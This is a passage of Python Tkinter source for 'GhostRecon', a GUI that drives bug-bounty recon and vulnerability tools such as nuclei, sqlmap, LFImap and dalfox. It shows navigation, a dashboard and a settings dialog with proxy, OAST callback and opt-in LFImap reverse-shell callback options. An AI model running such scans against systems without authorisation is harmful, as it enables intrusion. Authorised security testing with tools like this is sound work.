        "JS & Secrets": "javascript jsluice endpoints api keys",
        "Takeover": "cname dangling dnsx subzy",
        "Vhosts": "virtual hosts host header",
        "API Routes": "kiterunner kr assetnote swagger rest",
        "Screenshots": "gowitness gallery images",
        "Dir Busting": "dirb ffuf directories files fuzz wordlist brute force",
        "Parameters": "arjun hidden params",
        "403 Bypass": "401 forbidden unauthorized",
        "Nuclei": "templates cve vulnerabilities scanner",
        "SSRF": "server-side request forgery metadata callback dorks",
        "CORS": "corsy cross-origin",
        "CRLF": "crlfuzz header injection response splitting",
        "Open Redirect": "redirection url",
        "SQLi · SQLMap": "sql injection database",
        "LFI · LFImap": "local file inclusion path traversal rfi",
        "XSS · Dalfox": "cross-site scripting",
        "WPScan": "wordpress plugins themes",
        "Nikto": "web server scan",
        "Secrets": "gitleaks trufflehog git repository credentials",
        "Exposure": ".env .git backups config sensitive files",
        "File Analysis": "strings trufflehog binary exe dll archive",
    }
    # Dashboard tiles: (state key, label, page it opens)
    DASH_TILES = (("subdomains", "Subdomains", "Subdomains"),
                  ("live_hosts", "Live hosts", "Live Hosts"),
                  ("urls", "URLs", "URLs & Patterns"),
                  ("file_urls", "File URLs", "URLs & Patterns"),
                  ("dirs", "Directories", "Dir Busting"),
                  ("js_endpoints", "JS endpoints", "JS & Secrets"),
                  ("nuclei", "Nuclei hits", "Nuclei"))
    # Pages that can take their target from a file, which then wins over the URL
    RUN_FILES = {"SQLi · SQLMap": ("sqlmap_reqfile", "sqlmap_bulk"),
                 "LFI · LFImap": ("lfi_reqfile", "lfi_urlfile"),
                 "XSS · Dalfox": ("dalfox_file",), "Secrets": ("secrets_path",)}
    # Buttons that share a page with its main scan
    RUN_NAMES = {"run_ssrf_payloads": "upload payloads", "run_fa_strings": "strings",
                 "run_fa_trufflehog": "trufflehog", "run_fa_extract": "extract archives",
                 "download_kite_wordlists": "wordlist download"}

    def __init__(self, master):
        self.master = master
        master.title("GhostRecon — @TitoSantana00")
        try:   # title-bar / taskbar icon; also inherited by every dialog
            self._icons = [make_ghost_icon(master, s) for s in (64, 32, 16)]
            master.iconphoto(True, *self._icons)
        except tk.TclError:
            pass
        master.geometry("1320x820")
        master.minsize(1000, 640)

        self.theme_name = "dark"
        self.running = False
        self.run_buttons = []          # all buttons disabled during a scan
        self.active_output = None      # Text widget the current scan streams into
        self.current_proc = None       # running subprocess (for Stop)
        self.stop_requested = False    # lets multi-target loops bail out on Stop

        # shared pipeline state (results carried between tabs)
        self.state = {
            "target": None,
            "outdir": None,
            "subdomains": [],
            "live_hosts": [],
            "live_urls": [],           # httpx results with scheme (http/https)
            "urls": [],
            "file_urls": [],           # stage-3 URLs pointing at docs/backups/etc.
            "dirs": [],                # merged dirb + ffuf findings
        }
        self._runs = []                # this session's scans, for the Dashboard
        self._found_from = {}          # state key -> what the run that set it scanned

        # Global request options (Burp proxy, headers, cookie, rate) shared by
        # every tool. Loaded from disk so they persist across runs.
        self.gopts = dict(DEFAULT_SETTINGS)
        self._load_settings()

        # Scope: parsed targets + compiled in/out patterns, and per-row checkboxes.
        self.scope = {"entries": [], "in_pats": [], "out_pats": [], "file": None}
        self._scope_checked = {}       # tree iid -> bool

        # Make sure go/pip user bin dirs are visible so freshly-installed tools resolve
        self._ensure_user_bin_path()

        self.style = ttk.Style()
        self._build_menu()
        self.create_welcome_screen()

    # ------------------------------------------------------------------ #
    # Welcome screen
    # ------------------------------------------------------------------ #
    def create_welcome_screen(self):
        self.master.grid_rowconfigure(0, weight=1)
        self.master.grid_columnconfigure(0, weight=1)

        self.welcome_frame = ttk.Frame(self.master, padding="20")
        self.welcome_frame.grid(row=0, column=0, sticky="nsew")
        self.welcome_frame.grid_rowconfigure(0, weight=1)
        self.welcome_frame.grid_rowconfigure(3, weight=1)
        self.welcome_frame.grid_columnconfigure(0, weight=1)

        ttk.Label(self.welcome_frame, text="👻 GhostRecon",
                  font=("Helvetica", 30, "bold")).grid(row=1, column=0, pady=(0, 6))
        ttk.Label(self.welcome_frame,
                  text="Subdomains · Live Hosts · URLs · Ports · Vulns · Dir Busting",
                  font=("Helvetica", 12)).grid(row=2, column=0, pady=(0, 20))

        start = ttk.Button(self.welcome_frame, text="Start",
                           command=self.show_main_screen)
        start.grid(row=3, column=0)
        self.apply_theme()

    def show_main_screen(self):
        self.welcome_frame.destroy()
        self.create_main_widgets()
        self.master.protocol("WM_DELETE_WINDOW", self._on_close)
        self.apply_theme()
        self.check_dependencies(initial=True)

    # ------------------------------------------------------------------ #
    # Menu
    # ------------------------------------------------------------------ #
    # ------------------------------------------------------------------ #
    # Global request options: persistence + command augmentation
    # ------------------------------------------------------------------ #
    @staticmethod
    def _settings_path():
        d = os.path.expanduser("~/.config/ghostrecon")
        return os.path.join(d, "settings.json")

    def _load_settings(self):
        try:
            with open(self._settings_path()) as f:
                saved = json.load(f)
            for k in DEFAULT_SETTINGS:
                if k in saved:
                    self.gopts[k] = saved[k]
        except (OSError, ValueError):
            pass   # no/with bad settings file -> keep defaults

    def _save_settings(self):
        path = self._settings_path()
        try:
            os.makedirs(os.path.dirname(path), exist_ok=True)
            with open(path, "w") as f:
                json.dump(self.gopts, f, indent=2)
            os.chmod(path, 0o600)   # may hold a session cookie -> keep it private
        except OSError as e:
            messagebox.showwarning("Settings", f"Could not save settings:\n{e}")

    def _all_headers(self):
        """Every header to send: user headers + Cookie + X-Bug-Bounty + UA."""
        headers = []
        for h in self.gopts["headers"]:
            if ":" in h:
                headers.append(h.strip())
        if self.gopts["cookie"].strip():
            headers.append(f"Cookie: {self.gopts['cookie'].strip()}")
        if self.gopts["bb_on"] and self.gopts["bb_value"].strip():
            headers.append(f"{self.gopts['bb_header'].strip()}: "
                           f"{self.gopts['bb_value'].strip()}")
        if self.gopts["browser_ua"]:
            headers.append(f"User-Agent: {BROWSER_UA}")
        return headers

    def _proxy_url(self):
        return self.gopts["proxy_url"].strip() if self.gopts["proxy_on"] else None

    def augment(self, cmd, tool):
        """Return cmd (a list) with the global proxy, headers and rate cap added
        in `tool`'s own flag syntax. Unknown options for a tool are skipped."""
        if not isinstance(cmd, list):
            return cmd   # shell-string commands are augmented by their builders
        cmd = list(cmd)
        proxy = self._proxy_url()
        if proxy and tool in PROXY_FLAG:
            if tool not in SOCKS_ONLY:
                cmd += [PROXY_FLAG[tool], proxy]
            elif re.match(r'^socks5h?://', proxy, re.I):
                cmd += [PROXY_FLAG[tool],
                        re.sub(r'^socks5h?://', '', proxy, flags=re.I)
                        if tool == "naabu" else proxy]
        rate = self.gopts["rate"]
        if rate and tool in RATE_FLAG:
            cmd += [RATE_FLAG[tool], str(rate)]
        headers = self._all_headers()
        if headers and tool in HEADER_STYLE:
            flag, style = HEADER_STYLE[tool]
            if style == "repeat":
                for h in headers:
                    cmd += [flag, h]
            elif style == "join":
                cmd += [flag, "; ".join(headers)]
            elif style == "nl":
                cmd += [flag, "\n".join(headers)]
        return cmd

    def nuclei_oob_args(self):
        """nuclei interactsh/OAST flags for the configured callback server."""
        if self.gopts["oob_disable"]:
            return ["-ni"]            # no-interactsh: skip OAST templates entirely
        args = []
        if self.gopts["oob_server"].strip():
            args += ["-iserver", self.gopts["oob_server"].strip()]
            if self.gopts["oob_token"].strip():
                args += ["-itoken", self.gopts["oob_token"].strip()]
        return args

    def proxy_summary(self):
        p = self._proxy_url()
        bits = []
        if p:
            bits.append(f"proxy {p}")
        if self._all_headers():
            bits.append(f"{len(self._all_headers())} header(s)")
        if self.gopts["rate"]:
            bits.append(f"{self.gopts['rate']} req/s")
        if self.gopts["oob_disable"]:
            bits.append("OAST off")
        elif self.gopts["oob_server"].strip():
            bits.append(f"OAST {self.gopts['oob_server'].strip()}")
        return " · ".join(bits) if bits else "no global options set"

    def open_global_settings(self):
        win = tk.Toplevel(self.master)
        win.title("Global request settings")
        win.geometry("660x780")
        t = THEMES[self.theme_name]
        win.configure(bg=t["bg"])
        frm = ttk.Frame(win, padding=14)
        frm.pack(fill="both", expand=True)
        frm.columnconfigure(1, weight=1)
        g = self.gopts
        row = 0

        def section(title):
            nonlocal row
            ttk.Label(frm, text=title, font=("Helvetica", 11, "bold")
                      ).grid(row=row, column=0, columnspan=3, sticky="w", pady=(10, 2))
            row += 1

        section("Burp / upstream proxy")
        proxy_on = tk.BooleanVar(value=g["proxy_on"])
        ttk.Checkbutton(frm, text="Route tool traffic through a proxy",
                        variable=proxy_on).grid(row=row, column=0, columnspan=3, sticky="w")
        row += 1
        ttk.Label(frm, text="Proxy URL:").grid(row=row, column=0, sticky="w")
        proxy_url = tk.StringVar(value=g["proxy_url"])
        ttk.Entry(frm, textvariable=proxy_url).grid(row=row, column=1, columnspan=2,
                                                    sticky="ew", padx=4)
        row += 1
        ttk.Label(frm, text="Burp default is http://127.0.0.1:8080. Applies to httpx, "
                            "katana, nuclei, ffuf, dirb,\nwpscan, nikto, sqlmap, dalfox, "
                            "curl probes. naabu/dnsx only use a socks5:// proxy.",
                  foreground=t["tab_fg"]).grid(row=row, column=0, columnspan=3,
                                               sticky="w", pady=(0, 4))
        row += 1

        section("Custom headers (one per line, \"Name: Value\")")
        headers_txt = tk.Text(frm, height=5, wrap=tk.NONE, font=("Courier New", 10),
                              bg=t["text_bg"], fg=t["text_fg"], insertbackground=t["text_fg"])
        headers_txt.grid(row=row, column=0, columnspan=3, sticky="ew")
        headers_txt.insert("1.0", "\n".join(g["headers"]))
        row += 1
        ttk.Label(frm, text="Cookie:").grid(row=row, column=0, sticky="w", pady=(4, 0))
        cookie = tk.StringVar(value=g["cookie"])
        ttk.Entry(frm, textvariable=cookie).grid(row=row, column=1, columnspan=2,
                                                 sticky="ew", padx=4, pady=(4, 0))
        row += 1

        section("Bug-bounty identification header")
        bb_on = tk.BooleanVar(value=g["bb_on"])
        ttk.Checkbutton(frm, text="Send an identifying header (many programs require it)",
                        variable=bb_on).grid(row=row, column=0, columnspan=3, sticky="w")
        row += 1
        bbframe = ttk.Frame(frm)
        bbframe.grid(row=row, column=0, columnspan=3, sticky="ew")
        ttk.Label(bbframe, text="Header:").pack(side="left")
        bb_header = tk.StringVar(value=g["bb_header"])
        ttk.Entry(bbframe, textvariable=bb_header, width=18).pack(side="left", padx=4)
        ttk.Label(bbframe, text="Value (e.g. your H1/username):").pack(side="left")
        bb_value = tk.StringVar(value=g["bb_value"])
        ttk.Entry(bbframe, textvariable=bb_value).pack(side="left", fill="x",
                                                       expand=True, padx=4)
        row += 1

        section("Throttle / fingerprint")
        uaframe = ttk.Frame(frm)
        uaframe.grid(row=row, column=0, columnspan=3, sticky="ew")
        browser_ua = tk.BooleanVar(value=g["browser_ua"])
        ttk.Checkbutton(uaframe, text="Send a real-browser User-Agent",
                        variable=browser_ua).pack(side="left")
        ttk.Label(uaframe, text="   Global max req/s (0 = unlimited):").pack(side="left")
        rate = tk.IntVar(value=g["rate"])
        ttk.Spinbox(uaframe, from_=0, to=1000, width=6, textvariable=rate
                    ).pack(side="left", padx=4)
        row += 1
        ttk.Label(frm, text="Rate cap applies to httpx, nuclei, katana, naabu. Dir Busting\n"
                            "keeps its own per-scan throttle.", foreground=t["tab_fg"]
                  ).grid(row=row, column=0, columnspan=3, sticky="w", pady=(0, 6))
        row += 1

        section("Out-of-band / OAST (interactsh · Collaborator)")
        ttk.Label(frm, text="interactsh server:").grid(row=row, column=0, sticky="w")
        oob_server = tk.StringVar(value=g["oob_server"])
        ttk.Entry(frm, textvariable=oob_server).grid(row=row, column=1, columnspan=2,
                                                     sticky="ew", padx=4)
        row += 1
        ttk.Label(frm, text="interactsh token:").grid(row=row, column=0, sticky="w")
        oob_token = tk.StringVar(value=g["oob_token"])
        ttk.Entry(frm, textvariable=oob_token, show="*").grid(row=row, column=1,
                                                             columnspan=2, sticky="ew", padx=4)
        row += 1
        ttk.Label(frm, text="Callback host:").grid(row=row, column=0, sticky="w")
        hostframe = ttk.Frame(frm)
        hostframe.grid(row=row, column=1, columnspan=2, sticky="ew", padx=4)
        hostframe.columnconfigure(0, weight=1)
        oob_host = tk.StringVar(value=g["oob_host"])
        ttk.Entry(hostframe, textvariable=oob_host).grid(row=0, column=0, sticky="ew")

        def copy_host():
            h = oob_host.get().strip()
            if h:
                self.master.clipboard_clear()
                self.master.clipboard_append(h)
                self.update_status(f"Copied callback host: {h}")
        ttk.Button(hostframe, text="Copy", command=copy_host).grid(row=0, column=1, padx=(4, 0))
        row += 1
        oob_disable = tk.BooleanVar(value=g["oob_disable"])
        ttk.Checkbutton(frm, text="Disable OAST entirely (nuclei -ni) — for programs that "
                                 "forbid out-of-band testing", variable=oob_disable
                        ).grid(row=row, column=0, columnspan=3, sticky="w")
        row += 1
        lfi_cb = tk.BooleanVar(value=g["lfi_allow_callbacks"])
        ttk.Checkbutton(frm, text="Allow LFImap external callbacks (RFI / reverse shell / "
                                 "--callback) on the LFImap page", variable=lfi_cb
                        ).grid(row=row, column=0, columnspan=3, sticky="w")
        row += 1
        ttk.Label(frm, text="Off by default: LFImap runs only local-inclusion techniques and "
                            "never reaches out-of-band.\nTurn on only when a program permits it; "
                            "set the Callback host above for the payload target.",
                  foreground=t["tab_fg"]).grid(row=row, column=0, columnspan=3,
                                               sticky="w", pady=(0, 6))
        row += 1
        ttk.Label(frm, text="Server + token drive nuclei's interactsh (-iserver/-itoken). "
                            "The callback host is\nyours to paste into manual payloads / "
                            "Burp Collaborator (use Copy).", foreground=t["tab_fg"]
                  ).grid(row=row, column=0, columnspan=3, sticky="w", pady=(0, 6))
        row += 1

        section("API keys (passive subdomain sources)")
        ttk.Label(frm, text="Shodan API key:").grid(row=row, column=0, sticky="w")
        shodan_key = tk.StringVar(value=g.get("shodan_api_key", ""))
        ttk.Entry(frm, textvariable=shodan_key, show="*").grid(
            row=row, column=1, columnspan=2, sticky="ew", padx=4)
        row += 1
        ttk.Label(frm, text="VirusTotal API key:").grid(row=row, column=0, sticky="w")
        vt_key = tk.StringVar(value=g.get("virustotal_api_key", ""))
        ttk.Entry(frm, textvariable=vt_key, show="*").grid(
            row=row, column=1, columnspan=2, sticky="ew", padx=4)
        row += 1
        ttk.Label(frm, text="AlienVault OTX API key:").grid(row=row, column=0, sticky="w")
        otx_key = tk.StringVar(value=g.get("otx_api_key", ""))
        ttk.Entry(frm, textvariable=otx_key, show="*").grid(
            row=row, column=1, columnspan=2, sticky="ew", padx=4)
        row += 1
        ttk.Label(frm, text="Used by the Subdomains page. OTX anonymous access is now "
                            "rate-limited — a free key is recommended.\nKeys are stored "
                            "locally in settings.json (chmod 600) and sent only to their "
                            "own service.", foreground=t["tab_fg"]
                  ).grid(row=row, column=0, columnspan=3, sticky="w", pady=(0, 6))
        row += 1

        btns = ttk.Frame(frm)
        btns.grid(row=row, column=0, columnspan=3, sticky="e", pady=(8, 0))

        def save():
            try:   # IntVar.get() raises on blank/non-numeric spinbox text
                rate_val = int(rate.get())
            except (tk.TclError, ValueError):
                rate_val = 0
            px = proxy_url.get().strip()
            if proxy_on.get() and not re.match(r'^(https?|socks5h?)://', px, re.I):
                messagebox.showwarning("Proxy", "Proxy URL must start with http://, "
                                               "https:// or socks5://.", parent=win)
                return
            self.gopts.update({
                "proxy_on": proxy_on.get(), "proxy_url": px or DEFAULT_SETTINGS["proxy_url"],
                "headers": [ln.strip() for ln in
                            headers_txt.get("1.0", tk.END).splitlines() if ln.strip()],
                "cookie": cookie.get().strip(),
                "bb_on": bb_on.get(), "bb_header": bb_header.get().strip() or "X-Bug-Bounty",
                "bb_value": bb_value.get().strip(),
                "rate": max(0, rate_val), "browser_ua": browser_ua.get(),
                "oob_server": oob_server.get().strip(), "oob_token": oob_token.get().strip(),
                "oob_host": oob_host.get().strip(), "oob_disable": oob_disable.get(),
                "lfi_allow_callbacks": lfi_cb.get(),
                "shodan_api_key": shodan_key.get().strip(),
                "virustotal_api_key": vt_key.get().strip(),
                "otx_api_key": otx_key.get().strip(),
            })
            self._save_settings()
            self._refresh_lfi_callback_ui()
            self.update_status(f"Global settings saved — {self.proxy_summary()}")
            win.destroy()

        ttk.Button(btns, text="Cancel", command=win.destroy).pack(side="right", padx=4)
        ttk.Button(btns, text="Save", command=save).pack(side="right")

    def _build_menu(self):
        menubar = tk.Menu(self.master)
        view = tk.Menu(menubar, tearoff=0)
        view.add_command(label="Toggle dark/light", command=self.toggle_theme)
        menubar.add_cascade(label="View", menu=view)

        tools = tk.Menu(menubar, tearoff=0)
        tools.add_command(label="Check dependencies", command=self.check_dependencies)
        menubar.add_cascade(label="Tools", menu=tools)

        settings = tk.Menu(menubar, tearoff=0)
        settings.add_command(label="Global request settings (proxy / headers)…",
                             command=self.open_global_settings)
        settings.add_separator()
        settings.add_command(label="Install missing tools…",
                             command=self.open_install_dialog)
        settings.add_command(label="Update installed tools…",
                             command=self.open_update_dialog)
        settings.add_separator()
        settings.add_command(label="Update nuclei engine…",
                             command=self.update_nuclei_engine)
        settings.add_command(label="Update nuclei templates…",
                             command=self.update_nuclei_templates)
        menubar.add_cascade(label="Settings", menu=settings)
        self.master.config(menu=menubar)

    # ------------------------------------------------------------------ #
    # Main layout: sidebar on the left, one page at a time on the right
    # ------------------------------------------------------------------ #
    def create_main_widgets(self):
        self.master.grid_rowconfigure(0, weight=1)
        self.master.grid_rowconfigure(1, weight=0)
        self.master.grid_columnconfigure(0, weight=1)

        body = ttk.Frame(self.master)
        body.grid(row=0, column=0, sticky="nsew", padx=8, pady=8)
        body.rowconfigure(1, weight=1)
        body.columnconfigure(1, weight=1)
        side = ttk.Frame(body)
        side.grid(row=0, column=0, rowspan=2, sticky="ns", padx=(0, 8))
        side.rowconfigure(1, weight=1)
        self.nav_search = tk.StringVar()
        self.nav_box = ttk.Entry(side, textvariable=self.nav_search)
        self.nav_box.grid(row=0, column=0, columnspan=2, sticky="ew", pady=(0, 6))
        hint = ttk.Label(self.nav_box, text="Find a page (Ctrl+K)", style="Hint.TLabel",
                         cursor="xterm")
        hint.bind("<Button-1>", lambda e: self.nav_box.focus_set())
        self._nav_hint = hint
        self.nav_box.bind("<Return>", self._nav_open_first)
        self.nav_box.bind("<Escape>", lambda e: self.nav_search.set(""))
        self.nav = ttk.Treeview(side, show="tree", selectmode="browse", style="Nav.Treeview")
        self.nav.column("#0", width=185, stretch=False)
        self.nav.grid(row=1, column=0, sticky="ns")
        sb = ttk.Scrollbar(side, command=self.nav.yview)
        sb.grid(row=1, column=1, sticky="ns")
        self.nav["yscrollcommand"] = sb.set
        self.nav.tag_configure("group", font=("Helvetica", 10, "bold"))
        self.nav.bind("<<TreeviewSelect>>", self._on_nav)
        self.page_title = ttk.Label(body, font=("Helvetica", 14, "bold"))
        self.page_title.grid(row=0, column=1, sticky="w", padx=4, pady=(0, 2))

        self.notebook = PageHost(body, self._on_page)
        self.notebook.grid(row=1, column=1, sticky="nsew")

        self.outputs = {}  # page key -> output Text widget
        for build in (self._build_dashboard, self._build_scope_tab, self._build_notes_tab,
                      self._build_checklist_page, self._build_oneshot_tab,
                      self._build_subdomain_tab, self._build_livehost_tab,
                      self._build_url_tab, self._build_port_tab, self._build_vuln_tab,
                      self._build_dirbust_tab, self._build_fileanalysis_tab):
            build()
        for build in (self._build_js_subtab, self._build_takeover_subtab,
                      self._build_params_subtab, self._build_vhost_subtab,
                      self._build_api_subtab, self._build_screenshots_subtab,
                      self._build_bypass_subtab, self._build_wpscan_subtab,
                      self._build_nikto_subtab, self._build_sqlmap_subtab,
                      self._build_lfimap_subtab, self._build_dalfox_subtab,
                      self._build_cors_subtab, self._build_crlf_subtab,
                      self._build_openredirect_subtab, self._build_ssrf_subtab,
                      self._build_secrets_subtab, self._build_exposure_subtab):
            build(self.notebook)
        for group, pages in self.NAV:
            self.nav.insert("", tk.END, iid=f"group:{group}", text=group, open=True,
                            tags=("group",))
            for name in pages:
                self.nav.insert(f"group:{group}", tk.END, iid=name, text=name)
        self.nav_search.trace_add("write", self._nav_filter)
        self._nav_filter()
        self.master.bind_all("<Control-k>", self._nav_focus)
        # text boxes bind Ctrl+K to "delete to end of line", so replace that too
        for cls in ("Text", "TEntry", "TCombobox", "TSpinbox"):
            self.master.bind_class(cls, "<Control-k>", self._nav_focus)
        self.notebook.select("Dashboard")

        # Bottom control/status bar
        bottom = ttk.Frame(self.master, padding=(8, 4))
        bottom.grid(row=1, column=0, sticky="ew")
        bottom.columnconfigure(1, weight=1)

        self.progress = ttk.Progressbar(bottom, mode="indeterminate", length=160)
        self.progress.grid(row=0, column=0, padx=(0, 8))

        self.status_label = ttk.Label(bottom, text="Ready", anchor="w")
        self.status_label.grid(row=0, column=1, sticky="ew")

        self.stop_button = ttk.Button(bottom, text="Stop", command=self.stop_scan,
                                       state=tk.DISABLED)
        self.stop_button.grid(row=0, column=2, padx=4)
        ttk.Button(bottom, text="Save Output",
                   command=self.save_active_output).grid(row=0, column=3, padx=4)
        ttk.Button(bottom, text="Clear Output",
                   command=self.clear_active_output).grid(row=0, column=4, padx=4)
        ttk.Button(bottom, text="Clear Input",
                   command=self.clear_active_input).grid(row=0, column=5, padx=4)

    def _on_nav(self, _event=None):
        """Sidebar click: open the page (group headings only fold)."""
        sel = self.nav.selection()
        if sel and sel[0] in self.notebook.tabs():
            self.notebook.select(sel[0])

    def _on_page(self, name):
        """Page changed, by click or by code: keep sidebar and title in step."""
        if self.nav_search.get():
            self.nav_search.set("")         # bring the full list back
        group = next(g for g, pages in self.NAV if name in pages)
        self.page_title.config(text=f"{group}  ›  {name}")
        if self.nav.selection() != (name,):
            self.nav.selection_set(name)
        if name == self.nav.get_children(f"group:{group}")[0]:
            self.nav.see(f"group:{group}")  # keep the heading in view too
        self.nav.see(name)
        if name == "Checklist":
            self._cl_on_show()
        elif name == "Dashboard":
            self._dash_refresh()

    # --- Sidebar search --------------------------------------------------- #
    def _nav_focus(self, event=None):
        """Ctrl+K: jump to the search box (not from a dialog)."""
        try:
            if event and event.widget.winfo_toplevel() is not self.master:
                return None
        except AttributeError:      # a combobox's popup list, known only by name
            return None
        self.nav_box.focus_set()
        self.nav_box.select_range(0, tk.END)
        return "break"

    def _nav_find(self, query):
        """Pages matching every word of `query`, best first: by name, then by
        NAV_WORDS, then by the text of the labels and buttons on the page."""
        if not hasattr(self, "_nav_text"):
            def texts(widget):
                for child in widget.winfo_children():
                    if "text" in child.keys():
                        yield str(child.cget("text"))
                    yield from texts(child)
            self._nav_text = {name: " ".join(texts(frame)).lower()
                              for name, frame in self.notebook._pages.items()}
        words = query.lower().split()

        def has(text, word):        # at the start of a word: "api" but not "rapid"
            return re.search(r"(?<![a-z0-9])" + re.escape(word), text)
        hits = []
        for _group, pages in self.NAV:
            for name in pages:
                low = name.lower()
                known = f"{low} {self.NAV_WORDS.get(name, '')}"
                if all(w in low for w in words):
                    rank = 0 if low.startswith(words[0]) else 1
                elif all(has(known, w) for w in words):
                    rank = 2
                elif all(has(f"{known} {self._nav_text[name]}", w) for w in words):
                    rank = 4 if name == "One-Stop" else 3   # it names every tool
                else:
                    continue
                hits.append((rank, name))
        return [name for _rank, name in sorted(hits, key=lambda h: h[0])]

    def _nav_filter(self, *_):
        """Show the matching pages as a flat list, or the groups if not searching."""
        nav, query = self.nav, self.nav_search.get().strip()
        if self.nav_search.get():
            self._nav_hint.place_forget()
        else:
            self._nav_hint.place(x=4, rely=0.5, anchor="w")
        if nav.exists("none"):
            nav.delete("none")
        for i, (group, pages) in enumerate(self.NAV):
            nav.move(f"group:{group}", "", i)
            for j, name in enumerate(pages):
                nav.move(name, f"group:{group}", j)
        if not query:
            return
        nav.detach(*nav.get_children())
        hits = self._nav_find(query)
        for i, name in enumerate(hits):
            nav.move(name, "", i)
        if not hits:
            nav.insert("", tk.END, iid="none", text="No page matches")
        nav.yview_moveto(0)

    def _nav_open_first(self, _event=None):
        query = self.nav_search.get().strip()
        hits = self._nav_find(query) if query else []
        if hits:
            self.nav_search.set("")
            self._select_tab(hits[0])
            self.nav.focus_set()
        return "break"

    # --- Page: Dashboard -------------------------------------------------- #
    def _build_dashboard(self):
        tab = ttk.Frame(self.notebook, padding=10)
        self.notebook.add(tab, text="Dashboard")
        tab.columnconfigure(0, weight=1)
        tab.rowconfigure(4, weight=1)
        tab.rowconfigure(6, weight=1)

        top = ttk.Frame(tab)
        top.grid(row=0, column=0, sticky="ew")
        top.columnconfigure(1, weight=1)
        self.dash_info = {}
        for i, name in enumerate(("Target", "Scope", "Results")):
            ttk.Label(top, text=f"{name}:").grid(row=i, column=0, sticky="w", pady=1)
            self.dash_info[name] = ttk.Label(top)
            self.dash_info[name].grid(row=i, column=1, sticky="w", padx=8)
        self.dash_open = ttk.Button(top, text="Open results folder",
                                    command=self._dash_open_results)
        self.dash_open.grid(row=0, column=2, rowspan=3, sticky="e")

        ttk.Label(tab, text="Found this session", font=("Helvetica", 11, "bold")
                  ).grid(row=1, column=0, sticky="w", pady=(12, 4))
        tiles = ttk.Frame(tab)
        tiles.grid(row=2, column=0, sticky="ew")
        self.dash_tiles = {}
        for i, (key, _label, page) in enumerate(self.DASH_TILES):
            tiles.columnconfigure(i, weight=1, uniform="tile")
            btn = ttk.Button(tiles, style="Tile.TButton", width=1,
                             command=lambda p=page: self._select_tab(p))
            btn.grid(row=0, column=i, sticky="ew", padx=(0 if i == 0 else 6, 0))
            self.dash_tiles[key] = btn

        def table(row, columns, on_open):
            wrap = ttk.Frame(tab)
            wrap.grid(row=row, column=0, sticky="nsew")
            wrap.rowconfigure(0, weight=1)
            wrap.columnconfigure(0, weight=1)
            tree = ttk.Treeview(wrap, columns=[c[0] for c in columns], show="headings",
                                height=4, selectmode="browse")
            for name, width, stretch in columns:
                tree.heading(name, text=name, anchor="w")
                tree.column(name, width=width, stretch=stretch, anchor="w")
            tree.grid(row=0, column=0, sticky="nsew")
            bar = ttk.Scrollbar(wrap, command=tree.yview)
            bar.grid(row=0, column=1, sticky="ns")
            tree["yscrollcommand"] = bar.set

            def opened(event):
                row_id = (tree.identify_row(event.y) if event.type == tk.EventType.ButtonPress
                          else tree.focus())
                if row_id:
                    on_open(row_id)
            tree.bind("<Double-1>", opened)
            tree.bind("<Return>", opened)
            return tree

        self.dash_runs_label = ttk.Label(tab, font=("Helvetica", 11, "bold"))
        self.dash_runs_label.grid(row=3, column=0, sticky="w", pady=(12, 4))
        self.dash_runs = table(4, (("Started", 70, False), ("Page", 210, False),
                                   ("Input", 220, True), ("Took", 80, False),
                                   ("Result", 130, True)),
                               lambda rid: self._select_tab(self._runs[int(rid)]["page"]))
        self.dash_cl_label = ttk.Label(tab, font=("Helvetica", 11, "bold"))
        self.dash_cl_label.grid(row=5, column=0, sticky="w", pady=(12, 4))
        self.dash_cl = table(6, (("Target", 220, True), ("Handled", 110, False),
                                 ("Done", 60, False), ("Findings", 75, False),
                                 ("N/A", 50, False), ("Updated", 150, False)),
                             self._dash_open_checklist)
        self._dash_job = None

    def _dash_refresh(self):
        """Redraw the Dashboard. Repeats while a scan runs and it is on screen."""
        if self._dash_job:
            self.master.after_cancel(self._dash_job)
            self._dash_job = None
        if self.notebook.select() != "Dashboard":
            return
        self._note_found()
        outdir = self.state["outdir"]
        self.dash_info["Target"].config(text=self.state["target"] or "none yet")
        self.dash_info["Scope"].config(text=self.scope_label.cget("text"))
        self.dash_info["Results"].config(
            text=os.path.relpath(outdir, os.path.dirname(os.path.abspath(__file__)))
            if outdir else "none yet")
        self.dash_open.config(state=tk.NORMAL if outdir else tk.DISABLED)
        for key, label, _page in self.DASH_TILES:
            n, source = len(self.state.get(key) or []), self._found_from.get(key, "")
            source = source.replace(" more", "")
            if len(source) > 14:
                source = source[:13] + "…"
            self.dash_tiles[key].config(     # no source: no run has filled it yet
                text=f"{n if key in self._found_from else '–'}\n{label}\n{source}")

        def fill(tree, rows):
            selected = tree.selection()
            tree.delete(*tree.get_children())
            for iid, values in rows:
                tree.insert("", tk.END, iid=iid, values=values)
            tree.selection_set([i for i in selected if tree.exists(i)])

        def took(secs):
            return f"{secs:.0f} s" if secs < 120 else f"{secs / 60:.0f} min"
        self.dash_runs_label.config(text="Runs this session" if self._runs else
                                    "Runs this session: none yet. Start with One-Stop, "
                                    "or pick a page on the left.")
        fill(self.dash_runs, [
            (i, (run["at"], run["name"], run["input"],
                 took((run["end"] or time.time()) - run["start"]), run["result"]))
            for i, run in reversed(list(enumerate(self._runs)))])

        by = {}     # target -> [counts per status, last update], newest first
        known = self._cl_info if self.checklist else {}
        for target, cid, status, updated in self._cl_db().execute(
                "SELECT target, check_id, status, updated FROM checklist "
                "WHERE status != '' ORDER BY updated DESC"):
            if cid in known:
                counts = by.setdefault(target, [{}, updated])[0]
                counts[status] = counts.get(status, 0) + 1
        self.dash_cl_label.config(text="Checklist progress" if by else
                                  "Checklist progress: nothing marked yet.")
        fill(self.dash_cl, [
            (target, (target, f"{sum(c.values())} of {len(known)}", c.get("done", 0),
                      c.get("finding", 0), c.get("n/a", 0), updated[:16].replace("T", " ")))
            for target, (c, updated) in by.items()])
        if self.running:
            self._dash_job = self.master.after(2000, self._dash_refresh)

    def _dash_open_results(self):
        outdir = self.state["outdir"]
        if outdir and os.path.isdir(outdir):
            subprocess.Popen(["xdg-open", outdir], stdout=subprocess.DEVNULL,
                             stderr=subprocess.DEVNULL)

    def _dash_open_checklist(self, target):
        self.cl_target.set(target)
        self._cl_switch_target()
        self._select_tab("Checklist")

    def _run_input(self):
        """What the visible page is about to scan, for the Dashboard's run list."""
        page = self.notebook.select()
        if page == "File Analysis":
            return f"{len(self._fa_targets())} file(s)"
        for attr in self.RUN_FILES.get(page, ()):
            if getattr(self, attr).get().strip():
                return os.path.basename(getattr(self, attr).get().strip().rstrip("/"))
        for widget in self._find_inputs(self.notebook.page()):
            text = widget.get("1.0", tk.END) if isinstance(widget, tk.Text) else widget.get()
